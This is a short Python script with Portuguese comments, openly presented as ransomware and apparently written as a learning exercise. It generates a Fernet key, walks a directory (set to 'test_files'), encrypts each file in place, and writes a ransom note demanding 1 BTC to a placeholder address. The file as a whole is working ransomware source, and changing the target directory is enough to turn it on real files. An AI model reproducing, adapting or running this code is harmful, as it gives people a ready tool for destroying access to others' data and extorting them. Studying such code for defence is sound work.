from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia e salvá-la em um arquivo
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file .write(chave)

 #2. carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. criptografar um unico arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4 encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []

    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)     
    return lista

#5 mensagem de resgate
def criar_mensagem_resgate():
    with open("mensagem_resgate.txt", "w") as file:
        file.write("Seus arquivos foram criptografados. Para recuperá-los, envie 1 BTC para o endereço XYZ e envie o comprovante de pagamento.")
        file.write("Depois de recebermos o pagamento, enviaremos a chave de descriptografia.")

import os

#6. encontrar arquivos para criptografar
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado com sucesso. Seus arquivos foram criptografados!")

if __name__ == "__main__":
    main()




   
